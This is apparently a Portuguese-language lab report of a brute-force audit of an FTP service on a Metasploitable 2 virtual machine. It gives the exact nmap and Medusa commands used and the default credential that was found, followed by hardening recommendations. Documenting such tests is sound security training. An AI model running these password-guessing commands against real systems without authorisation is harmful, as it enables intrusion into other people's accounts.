# Auditoria de força bruta — Serviço FTP

## Objetivo
Verificar se o serviço FTP do ambiente de laboratório aceita credenciais fracas ou padrão.

## Ambiente
- Sistema de auditoria: Kali Linux
- Alvo: Metasploitable 2
- IP do alvo: 192.168.56.102
- Serviço: FTP
- Porta: 21
- Ferramenta: Medusa 2.3

## Identificação do serviço
Comando executado:

`nmap -sV -p 21 192.168.56.102`

Resultado:
- Porta 21/tcp aberta.
- Serviço FTP identificado como vsftpd 2.3.4.

## Teste controlado
Lista de senhas utilizada:
- 123456
- password
- msfadmin

Comando executado:

`medusa -h 192.168.56.102 -u msfadmin -P ~/auditoria-forca-bruta/wordlists/senhas-teste.txt -M ftp -t 1 -f -O ~/auditoria-forca-bruta/evidencias/medusa-ftp.txt`

## Resultado
A Medusa identificou uma credencial válida:

- Usuário: msfadmin
- Senha: msfadmin
- Status: SUCCESS

A senha padrão foi encontrada durante o teste. O resultado foi salvo em `evidencias/medusa-ftp.txt`.

## Análise
O teste demonstrou o risco de manter credenciais padrão em serviços expostos. Um invasor com acesso à rede poderia tentar combinações de senhas até encontrar uma credencial válida.

## Recomendações
- Alterar imediatamente credenciais padrão.
- Utilizar senhas fortes e exclusivas.
- Desativar o FTP quando não for necessário.
- Preferir SFTP ou FTPS para transferência de arquivos.
- Restringir o acesso ao serviço por firewall.
- Monitorar e registrar tentativas de autenticação.
- Aplicar controles contra tentativas repetidas de login.

## Observação de segurança
O teste foi realizado exclusivamente no ambiente virtual isolado, com finalidade educacional.
